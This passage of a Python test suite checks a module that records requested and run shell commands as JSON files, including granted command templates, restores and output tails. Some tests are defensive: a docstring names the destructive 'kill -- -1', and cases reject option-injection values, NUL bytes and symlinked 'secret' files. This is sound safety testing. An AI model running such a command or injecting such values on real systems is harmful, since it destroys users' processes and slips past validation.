    assert not (tmp_path / "nowhere").exists()


def test_no_sequence_of_writes_leaves_an_open_command_or_changes_a_file(tmp_path: Path) -> None:
    rng = random.Random(20261013)
    candidates = [ASKED, dataclasses.replace(ASKED, run=RUN), *ENDED]
    for trial in range(80):
        root = tmp_path / str(trial)
        held: dict[str, bytes] = {}
        for _ in range(rng.randrange(1, 9)):
            command = rng.choice(candidates)
            op = rng.choice(["request", "run", "end", "log", "tail"])
            if op == "request":
                cf.write_request(command, root)
            elif op == "run":
                cf.write_run(command, root)
            elif op == "end":
                cf.write_end(command, root)
            elif op == "log":
                log = cf.open_log(SID, CID, root)
                if not isinstance(log, Unwritten):
                    log.close()
            else:
                cf.write_tail(SID, CID, rng.randbytes(8), root)
            if not _dir(root).exists():
                assert not root.exists()
                continue
            now = _bytes_of(_dir(root))
            assert {k: now.get(k) for k in held} == held, "a file changed or went away"
            assert all(not name.endswith(".tmp") for name in now)
            held = now
            assert "request.json" in now
            # The writers alone never make a directory that cannot be read.
            read = _command(cf.read_command(SID, CID, root))
            assert not read.is_open
            assert (read.run is not None) == ("run.json" in now)


def test_a_json_file_over_the_cap_is_unreadable_and_one_at_it_is_read(tmp_path: Path) -> None:
    _written(cf.write_request(ASKED, tmp_path))
    path = _dir(tmp_path) / "request.json"
    obj = json.loads(path.read_text())
    path.unlink()
    room = cf.MAX_JSON_BYTES - len(json.dumps({**obj, "pad": ""}))
    path.write_text(json.dumps({**obj, "pad": "x" * room}))
    assert path.stat().st_size == cf.MAX_JSON_BYTES
    _command(cf.read_command(SID, CID, tmp_path))
    path.write_text(json.dumps({**obj, "pad": "x" * (room + 1)}))
    found = cf.read_command(SID, CID, tmp_path)
    assert isinstance(found, Unreadable) and "request.json" in found.reason


# -- formats and keys -------------------------------------------------------------


def test_a_newer_format_is_shown_named_and_added_to_by_nothing(tmp_path: Path) -> None:
    command = dataclasses.replace(ASKED, run=RUN)
    _record_all(command, tmp_path)
    path = _dir(tmp_path) / "request.json"
    newer = {**json.loads(path.read_text()), "format": cf.FORMAT + 1, "granted_by": "launch"}
    path.unlink()
    _put(path, newer)

    shown = _command(cf.read_command(SID, CID, tmp_path))
    assert shown.asked == ASKED.asked and isinstance(shown.end, End)
    restored = cf.restore(SID, tmp_path)
    assert restored.newer == (CID,) and restored.commands == (shown,)

    full = ENDED[0]
    for result in (
        cf.write_end(full, tmp_path),
        cf.open_log(SID, CID, tmp_path),
    ):
        assert isinstance(result, Unwritten) and "newer build" in result.reason, result
    assert sorted(os.listdir(_dir(tmp_path))) == ["request.json", "run.json"]
    assert json.loads(path.read_text()) == newer


def test_a_newer_request_takes_no_run(tmp_path: Path) -> None:
    _written(cf.write_request(ASKED, tmp_path))
    path = _dir(tmp_path) / "request.json"
    newer = {**json.loads(path.read_text()), "format": cf.FORMAT + 1}
    path.unlink()
    _put(path, newer)
    result = cf.write_run(dataclasses.replace(ASKED, run=RUN), tmp_path)
    assert isinstance(result, Unwritten) and "newer build" in result.reason
    refused = cf.write_end(_ended(_NEVER_ENDS[0], with_run=False), tmp_path)
    assert isinstance(refused, Unwritten) and "newer build" in refused.reason
    assert os.listdir(_dir(tmp_path)) == ["request.json"]


def test_a_newer_file_that_cannot_be_read_is_still_named_as_newer(tmp_path: Path) -> None:
    _written(cf.write_request(ASKED, tmp_path))
    _put(_dir(tmp_path) / "run.json", {"format": 7, "id": CID})
    restored = cf.restore(SID, tmp_path)
    assert restored.commands == () and restored.newer == (CID,)
    ((cid, reason),) = restored.unreadable
    assert cid == CID and "run.json" in reason and "format 7" in reason


# -- a granted run ----------------------------------------------------------------


def _granted_command(**values: str) -> Command:
    from pptmstr import grant
    from pptmstr.command import Granted

    template = grant.parse("gh pr view {number} --repo acme/api --json state")
    assert isinstance(template, grant.Template)
    granted = Granted(
        grant=grant.Grant(template=template, program="/usr/bin/gh"),
        values=tuple((values or {"number": "15109"}).items()),
    )
    run = Run(
        text=granted.text,
        shell="",
        cwd="/records/empty",
        timeout_s=60.0,
        started_at=1010.0,
        approval=granted,
    )
    return dataclasses.replace(ASKED, asked=granted.text, run=run, end=_RAN_ENDS[0])


def test_a_granted_run_is_written_as_the_granted_format_with_no_text_or_shell(
    tmp_path: Path,
) -> None:
    command = _granted_command()
    _record_all(command, tmp_path)
    on_disk = json.loads((_dir(tmp_path) / cf.RUN_NAME).read_text())
    assert on_disk["format"] == cf.GRANTED_FORMAT == 2
    assert "text" not in on_disk and "shell" not in on_disk
    assert on_disk[cf.APPROVAL_KEY] == {
        "kind": "granted",
        "template": "gh pr view {number} --repo acme/api --json state",
        "program": "/usr/bin/gh",
        "values": {"number": "15109"},
        "argv": ["/usr/bin/gh", "pr", "view", "15109", "--repo", "acme/api", "--json", "state"],
    }
    # Only run.json: the request and the end of a granted run are as any other's.
    for name in (cf.REQUEST_NAME, cf.END_NAME):
        assert json.loads((_dir(tmp_path) / name).read_text())["format"] == cf.FORMAT


def test_a_granted_run_reads_back_whole_and_is_not_newer_to_this_build(tmp_path: Path) -> None:
    command = _granted_command()
    _record_all(command, tmp_path)
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read == command and read.edited is False
    restored = cf.restore(SID, tmp_path)
    assert restored.commands == (command,) and restored.newer == () and not restored.unreadable


def test_a_granted_run_writes_its_own_request_before_its_run(tmp_path: Path) -> None:
    """
    Nobody asks for a granted run, so nothing else writes its request, and a
    run with no request is refused. ``write_run`` writes both; an operator's
    run still needs a request written before it.
    """
    command = _granted_command()
    _written(cf.write_run(command, tmp_path))
    _written(cf.write_end(command, tmp_path))
    assert sorted(os.listdir(_dir(tmp_path))) == ["end.json", "request.json", "run.json"]
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert command.run is not None
    assert read == command and read.run is not None and read.run.approval == command.run.approval

    elsewhere = tmp_path / "operator"
    refused = cf.write_run(ENDED[0], elsewhere)
    assert isinstance(refused, Unwritten) and "no request.json" in refused.reason


def test_a_granted_run_beside_another_request_is_not_recorded(tmp_path: Path) -> None:
    command = _granted_command()
    _written(cf.write_request(dataclasses.replace(command, reason="someone else's"), tmp_path))
    before = _bytes_of(_dir(tmp_path))
    refused = cf.write_run(command, tmp_path)
    assert isinstance(refused, Unwritten) and "is not this granted run's" in refused.reason
    assert _bytes_of(_dir(tmp_path)) == before


def test_the_operators_run_stays_at_format_one_with_no_approval(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    on_disk = json.loads((_dir(tmp_path) / cf.RUN_NAME).read_text())
    assert on_disk["format"] == cf.FORMAT == 1 and cf.APPROVAL_KEY not in on_disk
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read.run is not None and read.run.approval is BY_OPERATOR


def _run_before_grants(doc: Any, command_id: str) -> Run:
    """
    ``commandfile._run`` as a build before grants has it, word for word but
    for the name.
    """
    cf._own_id(doc, command_id)
    return Run(
        text=cf._asked(doc.obj, "text"),
        shell=cf._need(doc.obj, "shell", jsonfields.text),
        cwd=cf._need(doc.obj, "cwd", jsonfields.text),
        timeout_s=cf._need(doc.obj, "timeout_s", jsonfields.number),
        started_at=cf._need(doc.obj, "started_at", jsonfields.number),
    )


def test_a_build_before_grants_never_shows_a_granted_run(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    """
    That build reads a newer file from the keys it knows, so a newer format
    alone would have it show the run as the operator's. With no ``text`` to
    read it cannot make a ``Run``: the command is named unreadable and newer,
    and no row of it is shown. Its files are left as they are.
    """
    _record_all(_granted_command(), tmp_path)
    before = _bytes_of(_dir(tmp_path))
    monkeypatch.setattr(cf, "newest_format", lambda name: cf.FORMAT)
    monkeypatch.setattr(cf, "_run", _run_before_grants)
    restored = cf.restore(SID, tmp_path)
    assert restored.commands == () and restored.newer == (CID,)
    ((cid, reason),) = restored.unreadable
    assert cid == CID and reason.startswith("run.json: no 'text'") and "format 2" in reason
    assert _bytes_of(_dir(tmp_path)) == before


def _rewrite_run(tmp_path: Path, change: Any) -> Command | Unreadable:
    path = _dir(tmp_path) / cf.RUN_NAME
    obj = json.loads(path.read_text())
    path.unlink()
    _put(path, change(obj))
    return cf.read_command(SID, CID, tmp_path)


def _approval(obj: dict[str, Any], **fields: Any) -> dict[str, Any]:
    return {**obj, cf.APPROVAL_KEY: {**obj[cf.APPROVAL_KEY], **fields}}


@pytest.mark.parametrize(
    "change",
    [
        pytest.param(lambda o: {**o, "format": 1}, id="granted-at-format-1"),
        pytest.param(
            lambda o: {k: v for k, v in o.items() if k != cf.APPROVAL_KEY}, id="no-approval"
        ),
        pytest.param(lambda o: {**o, cf.APPROVAL_KEY: "granted"}, id="approval-not-an-object"),
        pytest.param(lambda o: _approval(o, kind="operator"), id="another-kind"),
        pytest.param(lambda o: _approval(o, kind=None), id="no-kind"),
        pytest.param(
            lambda o: _approval(o, argv=[*o[cf.APPROVAL_KEY]["argv"][:-1], "body"]),
            id="argv-is-not-the-template-filled",
        ),
        pytest.param(lambda o: _approval(o, values={"number": "15110"}), id="values-disagree"),
        pytest.param(lambda o: _approval(o, values={"number": "-1"}), id="value-refused"),
        pytest.param(lambda o: _approval(o, values={"number": 7}), id="value-not-text"),
        pytest.param(lambda o: _approval(o, values={}), id="value-missing"),
        pytest.param(lambda o: _approval(o, template="-x {number}"), id="template-refused"),
        pytest.param(lambda o: _approval(o, template="gh\u0000 {number}"), id="template-nul"),
        pytest.param(lambda o: _approval(o, program=None), id="program-missing"),
        pytest.param(lambda o: _approval(o, argv=[]), id="argv-empty"),
    ],
)
def test_a_granted_run_that_disagrees_with_itself_is_unreadable(
    tmp_path: Path, change: Any
) -> None:
    _record_all(_granted_command(), tmp_path)
    found = _rewrite_run(tmp_path, change)
    assert isinstance(found, Unreadable) and found.reason.startswith("run.json"), found


def test_an_operators_run_that_claims_an_approval_is_unreadable(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    granted = json.loads(
        json.dumps(cf._approval_obj(_granted_command().run.approval))  # type: ignore[union-attr, arg-type]
    )
    found = _rewrite_run(tmp_path, lambda o: {**o, cf.APPROVAL_KEY: granted})
    assert isinstance(found, Unreadable) and "approval" in found.reason


def test_a_later_run_with_no_approval_is_read_as_the_operators_from_its_known_keys(
    tmp_path: Path,
) -> None:
    _record_all(ENDED[0], tmp_path)
    found = _rewrite_run(tmp_path, lambda o: {**o, "format": cf.GRANTED_FORMAT + 1})
    read = _command(found)
    assert read.run is not None and read.run.approval is BY_OPERATOR
    assert cf.restore(SID, tmp_path).newer == (CID,)


_REQUIRED = {
    cf.REQUEST_NAME: ("id", "asker", "asked", "reason", "expects", "asked_at"),
    cf.RUN_NAME: ("id", "text", "shell", "cwd", "timeout_s", "started_at"),
    cf.END_NAME: ("id", "outcome", "at", "duration_s", "output_bytes", "tail"),
}
_WRONG: tuple[object, ...] = (None, True, 7, "7", [], {}, [SID], [SID, 3], ["other", None], 1e999)


def test_a_required_key_missing_or_mistyped_makes_that_file_unreadable(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    originals = {name: json.loads((_dir(tmp_path) / name).read_text()) for name in JSONS}
    serial = itertools.count(1)
    checked = 0
    for name, keys in _REQUIRED.items():
        optional = {
            "format",
            "stop_asked_at",
            "leftover",
            "unconfirmed",
            "escaped",
            "unreadable",
            cf.READS_RECORDED_KEY,
        }
        assert set(originals[name]) - optional == set(keys), "the table is the file's keys"
        for key in keys:
            good_type = type(originals[name][key])
            variants: list[dict[str, Any]] = [
                {k: v for k, v in originals[name].items() if k != key}
            ]
            for wrong in _WRONG:
                same = type(wrong) is good_type or (good_type is float and type(wrong) is int)
                if same and wrong not in ("7", [SID], [SID, 3], ["other", None], {}, 1e999):
                    continue
                if (
                    key in ("asked", "reason", "expects", "text", "shell", "cwd", "tail")
                    and wrong == "7"
                ):
                    continue
                variants.append({**originals[name], key: wrong})
            for variant in variants:
                cid = f"cmd-20261013T101500Z-{next(serial):012x}"
                directory = _dir(tmp_path, cid)
                directory.mkdir()
                for other in JSONS:
                    obj = variant if other == name else originals[other]
                    if obj.get("id") == CID:
                        obj = {**obj, "id": cid}
                    (directory / other).write_text(json.dumps(obj).replace("Infinity", "1e999"))
                found = cf.read_command(SID, cid, tmp_path)
                assert isinstance(found, Unreadable), (name, key, variant.get(key, "<missing>"))
                assert found.reason.startswith(name), found.reason
                checked += 1
    assert checked > 100
    # The untouched command is still read: one file's damage is one command's.
    assert cf.read_command(SID, CID, tmp_path) == ENDED[0]


@pytest.mark.parametrize(
    "outcome",
    [None, "exited", [], {}, {"kind": "exit"}, {"kind": "exited"}, {"kind": "exited", "code": True},
     {"kind": "exited", "code": "0"}, {"kind": "cancelled"}, {"kind": "cancelled", "by": "agent"},
     {"kind": "refused"}, {"kind": "not_started", "reason": 3}, {"kind": ["exited"], "code": 0}],
)  # fmt: skip
def test_an_outcome_this_build_does_not_know_is_not_read_as_one_it_does(
    tmp_path: Path, outcome: object
) -> None:
    _record_all(ENDED[0], tmp_path)
    path = _dir(tmp_path) / "end.json"
    obj = {**json.loads(path.read_text()), "outcome": outcome}
    path.unlink()
    _put(path, obj)
    found = cf.read_command(SID, CID, tmp_path)
    assert isinstance(found, Unreadable) and found.reason.startswith("end.json")


def test_a_withdrawal_written_before_reasons_were_kept_reads_with_none(tmp_path: Path) -> None:
    _record_all(_ended(_NEVER_ENDS[1], with_run=False), tmp_path)
    path = _dir(tmp_path) / "end.json"
    obj = json.loads(path.read_text())
    assert obj["outcome"] == {"kind": "withdrawn", "reason": ""}
    path.unlink()
    _put(path, {**obj, "outcome": {"kind": "withdrawn"}})
    assert _command(cf.read_command(SID, CID, tmp_path)).end == _NEVER_ENDS[1]


def test_a_stop_time_of_the_wrong_type_is_unreadable_and_an_absent_one_is_none(
    tmp_path: Path,
) -> None:
    _record_all(ENDED[0], tmp_path)
    path = _dir(tmp_path) / "end.json"
    obj = json.loads(path.read_text())
    path.unlink()
    _put(path, {k: v for k, v in obj.items() if k != "stop_asked_at"})
    assert _command(cf.read_command(SID, CID, tmp_path)).stop_asked_at is None
    path.unlink()
    _put(path, {**obj, "stop_asked_at": "soon"})
    assert isinstance(cf.read_command(SID, CID, tmp_path), Unreadable)


def test_a_request_filed_under_another_session_is_unreadable(tmp_path: Path) -> None:
    _record_all(ENDED[0], tmp_path)
    (tmp_path / "other").mkdir()
    os.rename(tmp_path / SID / "commands", tmp_path / "other" / "commands")
    found = cf.read_command("other", CID, tmp_path)
    assert isinstance(found, Unreadable) and "session" in found.reason


# -- restore ----------------------------------------------------------------------


def _cid(n: int) -> str:
    return f"cmd-20261013T101500Z-{n:012x}"


def test_restore_is_in_asked_order_and_ignores_what_is_not_a_command(tmp_path: Path) -> None:
    # Asked order is not id order: the ids here run the other way.
    for n, asked_at in ((5, 10.0), (4, 20.0), (3, 20.0), (2, 30.0)):
        _record_all(dataclasses.replace(ENDED[0], id=_cid(n), asked_at=asked_at), tmp_path)
    _written(cf.write_request(dataclasses.replace(ASKED, id=_cid(1), asked_at=5.0), tmp_path))
    base = tmp_path / SID / "commands"
    (base / "notes.txt").write_text("x")
    (base / "not-a-command").mkdir()
    (base / _cid(9)).write_text("a file, not a directory")
    os.symlink(base / _cid(5), base / _cid(8))
    (base / _cid(7)).mkdir()
    (base / _cid(6)).mkdir()
    (base / _cid(6) / "request.json").write_text("{")

    restored = cf.restore(SID, tmp_path)

    assert [c.id for c in restored.commands] == [_cid(1), _cid(5), _cid(3), _cid(4), _cid(2)]
    assert all(not c.is_open for c in restored.commands)
    assert isinstance(restored.commands[0].end, End)
    assert restored.commands[0].end.outcome == Lapsed()
    assert [cid for cid, _ in restored.unreadable] == [_cid(6), _cid(7)]
    assert (
        "request.json" in restored.unreadable[0][1] and "request.json" in restored.unreadable[1][1]
    )
    assert restored.newer == () and restored.problem is None


def test_restore_of_nothing_is_empty_and_not_a_problem(tmp_path: Path) -> None:
    assert cf.restore(SID, tmp_path) == Restored()
    (tmp_path / SID).mkdir()
    assert cf.restore(SID, tmp_path) == Restored()
    assert list((tmp_path / SID).iterdir()) == []


def test_restore_takes_a_bounded_number_of_entries_and_says_so(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    monkeypatch.setattr(cf, "MAX_COMMANDS", 3)
    for n in range(3):
        _written(cf.write_request(dataclasses.replace(ASKED, id=_cid(n)), tmp_path))
    assert cf.restore(SID, tmp_path).problem is None
    assert len(cf.restore(SID, tmp_path).commands) == 3
    for n in range(3, 6):
        _written(cf.write_request(dataclasses.replace(ASKED, id=_cid(n)), tmp_path))
    over = cf.restore(SID, tmp_path)
    assert over.problem is not None and "3" in over.problem
    assert len(over.commands) == 3 and over.unreadable == ()


def test_restore_of_a_commands_that_is_not_a_directory_is_a_problem(tmp_path: Path) -> None:
    (tmp_path / SID).mkdir()
    (tmp_path / SID / "commands").write_text("x")
    restored = cf.restore(SID, tmp_path)
    assert restored.commands == () and restored.problem is not None


def test_the_default_root_is_sessionfiles(tmp_path: Path, monkeypatch: pytest.MonkeyPatch) -> None:
    from pptmstr import sessionfile, settings

    monkeypatch.setattr(settings, "config_dir", lambda: tmp_path / "config")
    _record_all(ENDED[0], None)
    assert (sessionfile.root() / SID / "commands" / CID / "end.json").is_file()
    assert sessionfile.root() == tmp_path / "config" / "sessions"
    assert cf.read_command(SID, CID) == ENDED[0]
    assert cf.restore(SID).commands == (ENDED[0],)


# -- the tail ---------------------------------------------------------------------


def _with_log(root: Path, data: bytes) -> None:
    _record_all(dataclasses.replace(ASKED, run=RUN), root)
    log = cf.open_log(SID, CID, root)
    assert not isinstance(log, Unwritten)
    with log:
        log.write(data)


def test_the_tail_is_the_end_of_the_log_when_there_is_no_tail_file(tmp_path: Path) -> None:
    _with_log(tmp_path, b"one\ntwo\n")
    assert cf.tail(SID, CID, tmp_path) == "one\ntwo\n"


def test_the_tail_of_a_long_log_is_its_last_bytes_and_no_more(tmp_path: Path) -> None:
    data = b"".join(b"%07d\n" % n for n in range(40_000))
    _with_log(tmp_path, data)
    got = cf.tail(SID, CID, tmp_path)
    assert got.encode() == data[-cf.MAX_TAIL_FILE_BYTES :]
    assert got.endswith("0039999\n")


def test_the_tail_file_is_preferred_to_the_log(tmp_path: Path) -> None:
    _with_log(tmp_path, b"the start, cut here")
    _written(cf.write_tail(SID, CID, b"the real end\n", tmp_path))
    assert cf.tail(SID, CID, tmp_path) == "the real end\n"


def test_a_tail_file_that_cannot_be_read_is_not_answered_from_the_cut_log(tmp_path: Path) -> None:
    _with_log(tmp_path, b"the start, cut here")
    os.mkfifo(_dir(tmp_path) / "output.tail")
    assert cf.tail(SID, CID, tmp_path) == ""


def test_bytes_that_are_not_text_are_replaced(tmp_path: Path) -> None:
    _with_log(tmp_path, b"ok \xff\xfe \xe2\x82")
    assert cf.tail(SID, CID, tmp_path) == "ok �� �"


@pytest.mark.parametrize("kind", ["fifo", "link", "dir", "absent"])
def test_the_tail_of_anything_but_a_regular_file_is_empty_and_does_not_wait(
    tmp_path: Path, kind: str
) -> None:
    _record_all(dataclasses.replace(ASKED, run=RUN), tmp_path)
    path = _dir(tmp_path) / "output.log"
    secret = tmp_path / "secret"
    secret.write_text("not yours")
    if kind == "fifo":
        os.mkfifo(path)
    elif kind == "link":
        os.symlink(secret, path)
    elif kind == "dir":
        path.mkdir()
    assert cf.tail(SID, CID, tmp_path) == ""
    assert cf.tail(SID, _cid(404), tmp_path) == ""


# -- the process a run became, and a quit that did not see the end ----------------

STARTED = Started(pid=4242, pgid=4242, at=1010.5, start_ticks=987654, boot_id="b00t")


def test_the_started_record_round_trips_and_is_written_once(tmp_path: Path) -> None:
    running = dataclasses.replace(ASKED, run=RUN)
    assert isinstance(cf.write_started(SID, CID, STARTED, tmp_path), Unwritten), "no run yet"
    _record_all(running, tmp_path)
    assert cf.read_started(SID, CID, tmp_path) is None
    assert cf.write_started(SID, CID, STARTED, tmp_path) == Written(_dir(tmp_path) / "started.json")
    assert cf.read_started(SID, CID, tmp_path) == STARTED
    other = dataclasses.replace(STARTED, pid=7, pgid=7)
    assert cf.write_started(SID, CID, other, tmp_path) == Unwritten(cf.ALREADY_RECORDED)
    assert cf.read_started(SID, CID, tmp_path) == STARTED
    # It changes no state: the command reads as it did without it.
    assert cf.read_command(SID, CID, tmp_path) == dataclasses.replace(
        running, end=End(EndUnknown(), at=RUN.started_at)
    )
    bare = Started(pid=4242, pgid=4242, at=1.0)
    root = tmp_path / "bare"
    _record_all(running, root)
    _written(cf.write_started(SID, CID, bare, root))
    assert cf.read_started(SID, CID, root) == bare


def test_a_quit_that_did_not_see_the_end_is_on_the_record_until_an_end_is(
    tmp_path: Path,
) -> None:
    running = dataclasses.replace(ASKED, run=RUN)
    why = "its end had not been recorded in time"
    assert isinstance(cf.write_unconfirmed(SID, CID, why, 1500.0, 4242, tmp_path), Unwritten)
    _record_all(running, tmp_path)
    _written(cf.write_unconfirmed(SID, CID, why, 1500.0, 4242, tmp_path))
    assert cf.write_unconfirmed(SID, CID, "other", 1.0, None, tmp_path) == Unwritten(
        cf.ALREADY_RECORDED
    )
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read.end == End(EndUnknown(), at=RUN.started_at, unconfirmed=why)
    assert not read.is_open and read.unsupervised is None

    # The worker outlived the quit's bound and recorded the end after all.
    ended = dataclasses.replace(running, end=_RAN_ENDS[4])
    _written(cf.write_end(ended, tmp_path))
    assert cf.read_command(SID, CID, tmp_path) == ended

    root = tmp_path / "ended-first"
    _record_all(ended, root)
    refused = cf.write_unconfirmed(SID, CID, why, 1500.0, 4242, root)
    assert isinstance(refused, Unwritten) and "end.json" in refused.reason


def test_an_end_written_before_leftovers_were_counted_reads_as_not_recorded(
    tmp_path: Path,
) -> None:
    command = _ended(End(Exited(0), at=1020.0, duration_s=1.0, leftover=3), with_run=True)
    _record_all(command, tmp_path)
    path = _dir(tmp_path) / cf.END_NAME
    obj = json.loads(path.read_text())
    assert obj["leftover"] == 3 and obj["unconfirmed"] is None
    del obj["leftover"], obj["unconfirmed"]
    path.unlink()
    _put(path, obj)
    read = _command(cf.read_command(SID, CID, tmp_path))
    assert read.end is not None and read.end.leftover is None and read.end.unconfirmed is None
    for key, wrong in (("leftover", "3"), ("leftover", True), ("unconfirmed", 3)):
        path.unlink()
        _put(path, {**obj, key: wrong})
        assert isinstance(cf.read_command(SID, CID, tmp_path), Unreadable), (key, wrong)


_GOOD_SIDE_FILES: dict[str, dict[str, Any]] = {
    cf.STARTED_NAME: {
        "format": cf.FORMAT,
        "pid": 4242,
        "pgid": 4242,
        "at": 1.0,
        "start_ticks": 5,
        "boot_id": "b",
    },
    cf.UNCONFIRMED_NAME: {"format": cf.FORMAT, "reason": "not seen", "at": 2.0, "pid": 4242},
}

# Every state the three state files can be in, beside which a side file is put.
_SIDE_FILE_BASES: tuple[tuple[str, Command], ...] = (
    ("asked", ASKED),
    ("running", dataclasses.replace(ASKED, run=RUN)),
    *((f"ended-{index}", command) for index, command in enumerate(ENDED)),
)


@pytest.mark.parametrize("name", list(_GOOD_SIDE_FILES))
@pytest.mark.parametrize(
    "base", [base for _, base in _SIDE_FILE_BASES], ids=[i for i, _ in _SIDE_FILE_BASES]
)
def test_neither_side_file_however_it_got_there_opens_a_command_or_finds_a_process(
    tmp_path: Path, base: Command, name: str
) -> None:
    """
    ``started.json`` and ``unconfirmed.json`` in every state -- absent, good,
    a later build's, spoiled in each way -- beside each state the three state
    files can be in. The command read is the one read without them, but for
    the reason a good ``unconfirmed.json`` adds to an ``EndUnknown``; a spoiled
    ``started.json`` names no process; and nothing here says a process is alive.

    One case is one side file beside one base, in each of its states.
    """
    spoilers = _spoilers(tmp_path)
    good = _GOOD_SIDE_FILES[name]
    serial = itertools.count()
    for state in ("good", "newer", *spoilers):
        cid = f"cmd-20261013T101500Z-{next(serial):012x}"
        command = dataclasses.replace(base, id=cid)
        _record_all(command, tmp_path)
        plain = _command(cf.read_command(SID, cid, tmp_path))
        obj = {**good, "id": cid}
        path = _dir(tmp_path, cid) / name
        if state == "good":
            _put(path, obj)
        elif state == "newer":
            _put(path, {**obj, "format": cf.FORMAT + 1})
        else:
            spoilers[state](path, obj)
            for leftover in (tmp_path / "elsewhere.json",):
                leftover.unlink(missing_ok=True)
        read = _command(cf.read_command(SID, cid, tmp_path))
        assert not read.is_open and read.unsupervised is None and not read.owes_row
        expected = plain
        adds = (
            name == cf.UNCONFIRMED_NAME
            and state in ("good", "newer")
            and plain.end is not None
            and plain.end.outcome == EndUnknown()
            and base.end is None
        )
        if adds:
            assert plain.end is not None
            expected = dataclasses.replace(
                plain, end=dataclasses.replace(plain.end, unconfirmed="not seen")
            )
        assert read == expected, (base.end, name, state)
        found = cf.read_started(SID, cid, tmp_path)
        if name == cf.STARTED_NAME and state in ("good", "newer"):
            assert found == Started(4242, 4242, 1.0, 5, "b")
        else:
            assert found is None, (name, state)


def test_the_side_file_cases_are_every_base_beside_both_side_files(tmp_path: Path) -> None:
    """
    The cases above, counted: both side files, beside every outcome and the two
    open states, in good, newer and every spoiled state. Nothing the count reads
    writes a file.
    """
    assert set(_GOOD_SIDE_FILES) == {cf.STARTED_NAME, cf.UNCONFIRMED_NAME}
    assert len(_SIDE_FILE_BASES) == 2 + len(ENDED)
    states = 2 + len(_spoilers(tmp_path))
    assert len(_SIDE_FILE_BASES) * len(_GOOD_SIDE_FILES) * states > 400


@pytest.mark.parametrize("pid, pgid", [(0, 5), (1, 5), (5, 0), (5, 1), (-3, 5), (5, -5)])
def test_a_started_record_that_names_no_group_of_its_own_is_not_read(
    tmp_path: Path, pid: int, pgid: int
) -> None:
    """
    ``kill -- -1`` is every process the operator owns, and the row prints the
    line from this number.
    """
    _record_all(dataclasses.replace(ASKED, run=RUN), tmp_path)
    _put(
        _dir(tmp_path) / cf.STARTED_NAME,
        {"format": 1, "id": CID, "pid": pid, "pgid": pgid, "at": 1.0},
    )
    assert cf.read_started(SID, CID, tmp_path) is None
    with pytest.raises(ValueError):
        Started(pid=pid, pgid=pgid, at=1.0)


def test_a_process_seen_gone_is_recorded_once_and_only_after_one_was_started(
    tmp_path: Path,
) -> None:
    """
    ``gone.json`` is what stops a record being asked about at every start,
    until the number it holds is some other process's.
    """
    running = dataclasses.replace(ASKED, run=RUN)
    _written(cf.write_request(ASKED, tmp_path))
    _written(cf.write_run(running, tmp_path))
    assert cf.read_gone(SID, CID, tmp_path) is None
    refused = cf.write_gone(SID, CID, "nothing alive", 1500.0, tmp_path)
    assert isinstance(refused, Unwritten) and "started.json" in refused.reason
    _written(cf.write_started(SID, CID, STARTED, tmp_path))
    assert cf.read_gone(SID, CID, tmp_path) is None

    assert isinstance(cf.write_gone(SID, CID, "", 1500.0, tmp_path), Unwritten)
    assert cf.read_gone(SID, CID, tmp_path) is None
    assert cf.write_gone(SID, CID, "nothing alive", 1500.0, tmp_path) == Written(
        _dir(tmp_path) / "gone.json"
    )
    assert cf.read_gone(SID, CID, tmp_path) == "nothing alive"
    assert cf.write_gone(SID, CID, "other", 1.0, tmp_path) == Unwritten(cf.ALREADY_RECORDED)
    assert cf.read_gone(SID, CID, tmp_path) == "nothing alive"
    obj = json.loads((_dir(tmp_path) / "gone.json").read_text())
    assert obj == {"format": cf.FORMAT, "id": CID, "why": "nothing alive", "at": 1500.0}

    # It changes no state and is no end: the command reads as it did.
    read = cf.read_command(SID, CID, tmp_path)
    assert read == dataclasses.replace(running, end=End(EndUnknown(), at=RUN.started_at))
    assert cf.read_started(SID, CID, tmp_path) == STARTED


@pytest.mark.parametrize(
    "spoiled",
    [
        "{ not json",
        '{"format": 1, "id": "cmd-20261013T101500Z-0000000000ff", "why": "x"}',
        '{"format": 1, "id": "%s", "why": 3}',
        '{"format": 1, "id": "%s"}',
    ],
)
def test_a_gone_record_that_cannot_be_read_stops_nothing(tmp_path: Path, spoiled: str) -> None:
    """
    Read as absent: the process is then looked for, which is the answer that
    cannot hide one that is alive.
    """
    _written(cf.write_request(ASKED, tmp_path))
    _written(cf.write_run(dataclasses.replace(ASKED, run=RUN), tmp_path))
    (_dir(tmp_path) / "gone.json").write_text(spoiled % CID if "%s" in spoiled else spoiled)
    assert cf.read_gone(SID, CID, tmp_path) is None
    assert cf.read_gone("no-such-session", CID, tmp_path) is None


def test_a_release_is_recorded_once_beside_a_started_run_and_read_into_its_outcome(
    tmp_path: Path,
) -> None:
    """
    ``released.json`` is what keeps a released session released across a
    restart: read back, the command's outcome says the operator released it
    and with how many found, and it is no longer one to look for.
    """
    running = dataclasses.replace(ASKED, run=RUN)
    released = Released(at=1600.0, alive=3)
    look = "ps -o pid,pgid,lstart,args -s 4242"
    _written(cf.write_request(ASKED, tmp_path))
    _written(cf.write_run(running, tmp_path))
    refused = cf.write_released(SID, CID, released, look, tmp_path)
    assert isinstance(refused, Unwritten) and "started.json" in refused.reason
    assert cf.read_released(SID, CID, tmp_path) is None
    _written(cf.write_started(SID, CID, STARTED, tmp_path))

    assert cf.write_released(SID, CID, released, look, tmp_path) == Written(
        _dir(tmp_path) / cf.RELEASED_NAME
    )
    again = cf.write_released(SID, CID, Released(at=1.0, alive=1), "x", tmp_path)
    assert again == Unwritten(cf.ALREADY_RECORDED)
    assert cf.read_released(SID, CID, tmp_path) == released
    obj = json.loads((_dir(tmp_path) / cf.RELEASED_NAME).read_text())
    assert obj == {"format": cf.FORMAT, "id": CID, "at": 1600.0, "alive": 3, "look": look}

    read = cf.read_command(SID, CID, tmp_path)
    assert read == dataclasses.replace(
        running, end=End(EndUnknown(released=released), at=RUN.started_at)
    )
    (restored,) = cf.restore(SID, tmp_path).commands
    assert restored == read


def test_a_release_is_not_recorded_beside_an_end(tmp_path: Path) -> None:
    """With ``end.json`` the command's end is recorded: nothing of it was left to release."""
